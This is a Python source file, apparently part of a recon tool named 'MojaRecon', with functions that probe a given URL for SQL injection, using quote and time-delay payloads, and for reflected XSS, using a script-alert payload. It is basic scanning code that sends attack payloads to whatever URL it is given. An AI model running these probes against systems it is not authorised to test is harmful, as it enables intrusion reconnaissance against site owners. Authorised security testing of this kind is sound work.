import requests
import urllib.parse
from colorama import Fore, Style

def sqli_scan(url):
    result = [Fore.CYAN + f"\n[*] Initiating SQLi Vulnerability Scan on: {url}"]
    
    if "?" not in url:
        result.append(Fore.RED + "[-] Target URL must contain parameters (e.g., http://site.com/page.php?id=1)\n")
        return result
        
    # The classic SQLi payload list
    payloads = ["'", "''", "`", '""', "%)", "'; WAITFOR DELAY '0:0:5'--"]
    # Common database error signatures
    sql_errors = ["Syntax error", "SQL syntax", "mysql_fetch_array", "unclosed quotation mark", "PostgreSQL query failed"]
    
    vuln_found = False
    for payload in payloads:
        # We safely encode the payload so the web request doesn't break
        target = f"{url}{urllib.parse.quote(payload)}"
        try:
            resp = requests.get(target, timeout=5)
            # If any of the database errors reflect in the page text, we have a breach
            for error in sql_errors:
                if error.lower() in resp.text.lower():
                    result.append(Fore.RED + Style.BRIGHT + f"[!] SQL INJECTION VULNERABILITY FOUND!")
                    result.append(Fore.YELLOW + f"    Payload: {payload}")
                    result.append(Fore.YELLOW + f"    Error signature: '{error}'")
                    result.append(Fore.GREEN + f"    PoC URL: {target}")
                    vuln_found = True
                    break
            if vuln_found: break
        except requests.exceptions.RequestException:
            pass
            
    if not vuln_found:
        result.append(Fore.CYAN + "[*] No basic SQLi vulnerabilities detected.")
    result.append("\n")
    return result

def xss_scan(url):
    result = [Fore.CYAN + f"\n[*] Initiating Reflected XSS Scan on: {url}"]
    
    if "?" not in url:
        result.append(Fore.RED + "[-] Target URL must contain parameters.\n")
        return result

    # A classic alert payload
    payload = "<script>alert('MojaRecon_XSS')</script>"
    target = f"{url}{urllib.parse.quote(payload)}"
    
    try:
        resp = requests.get(target, timeout=5)
        # If our exact script tag is sitting in the raw HTML response, it executed
        if payload in resp.text:
            result.append(Fore.RED + Style.BRIGHT + f"[!] REFLECTED XSS VULNERABILITY FOUND!")
            result.append(Fore.YELLOW + f"    Payload: {payload}")
            result.append(Fore.GREEN + f"    PoC URL: {target}")
        else:
            result.append(Fore.CYAN + "[*] Target appears safe from basic Reflected XSS.")
    except requests.exceptions.RequestException:
        result.append(Fore.RED + "[!] Connection failed during scan.")
        
    result.append("\n")
    return result
